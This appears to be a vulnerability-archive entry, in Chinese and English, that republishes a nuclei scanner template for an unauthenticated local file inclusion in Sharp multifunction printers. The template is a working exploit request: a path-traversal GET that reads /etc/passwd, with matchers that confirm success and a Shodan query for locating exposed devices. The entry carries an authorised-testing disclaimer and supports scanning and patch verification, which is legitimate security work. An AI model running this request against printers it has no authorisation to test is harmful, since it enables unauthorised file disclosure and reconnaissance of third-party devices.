---
title: 'sharp-printers-lfi: Sharp Multifunction Printers - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: sharp
product: Sharp Multifunction Printers
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sharp-printers-lfi.yaml
biupoc_url: https://poc.biu.life/ti/gz8tySORgXyL67mo-xmfZ45jF3mrH4nscNajc81GpIJzPXPoMOO6D5jQiuoczDJCX3vIow97kOaZmGNZQfwczUjVBP7K4B4gG8fUb82miRHcwDjU0X4
references:
- https://pierrekim.github.io/blog/2024-06-27-sharp-mfp-17-vulnerabilities.html
- https://seclists.org/fulldisclosure/2024/Jul/0
- https://pierrekim.github.io/blog/2024-06-27-sharp-mfp-17-vulnerabilities.html#pre-auth-lfi
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://pentest-tools.com/vulnerabilities-exploits/sharp-multifunction-printers-directory-listing_22929
---

# sharp-printers-lfi: Sharp Multifunction Printers - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gz8tySORgXyL67mo-xmfZ45jF3mrH4nscNajc81GpIJzPXPoMOO6D5jQiuoczDJCX3vIow97kOaZmGNZQfwczUjVBP7K4B4gG8fUb82miRHcwDjU0X4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sharp Multifunction Printers
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

It was observed that Sharp printers are vulnerable to a local file inclusion without authentication. Any attacker can read any file located in the printer.

## PoC

```yaml
id: sharp-printers-lfi

info:
  name: Sharp Multifunction Printers - Local File Inclusion
  author: gy741
  severity: high
  description: |
    It was observed that Sharp printers are vulnerable to a local file inclusion without authentication. Any attacker can read any file located in the printer.
  remediation: |
    Apply all relevant security patches and product upgrades.
  reference:
    - https://pierrekim.github.io/blog/2024-06-27-sharp-mfp-17-vulnerabilities.html#pre-auth-lfi
    - https://jvn.jp/en/vu/JVNVU93051062/index.html
    - https://global.sharp/products/copier/info/info_security_2024-05.html
  classification:
    cpe: cpe:2.3:o:sharp:mx-3050v_firmware:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: sharp
    product: mx-3050v_firmware
    shodan-query: "Set-Cookie: MFPSESSIONID="
  tags: sharp,printer,lfi,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/installed_emanual_down.html?path=/manual/../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/octet-stream; name=passwd"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c2215182521a1c424e8045b17000c7b533fe574292e5b297f6938045f37638a4022100d721c0380f96f9c974bbeebcd58a570d552f29bcac7b4179c9261b8072aac4c5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sharp-printers-lfi-sharp-multifunction-printers-local-file-inclusion.yaml`](../../pocs/2025/2025_sharp-printers-lfi-sharp-multifunction-printers-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sharp-printers-lfi.yaml
- https://pierrekim.github.io/blog/2024-06-27-sharp-mfp-17-vulnerabilities.html
- https://seclists.org/fulldisclosure/2024/Jul/0
- https://pierrekim.github.io/blog/2024-06-27-sharp-mfp-17-vulnerabilities.html#pre-auth-lfi
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://pentest-tools.com/vulnerabilities-exploits/sharp-multifunction-printers-directory-listing_22929
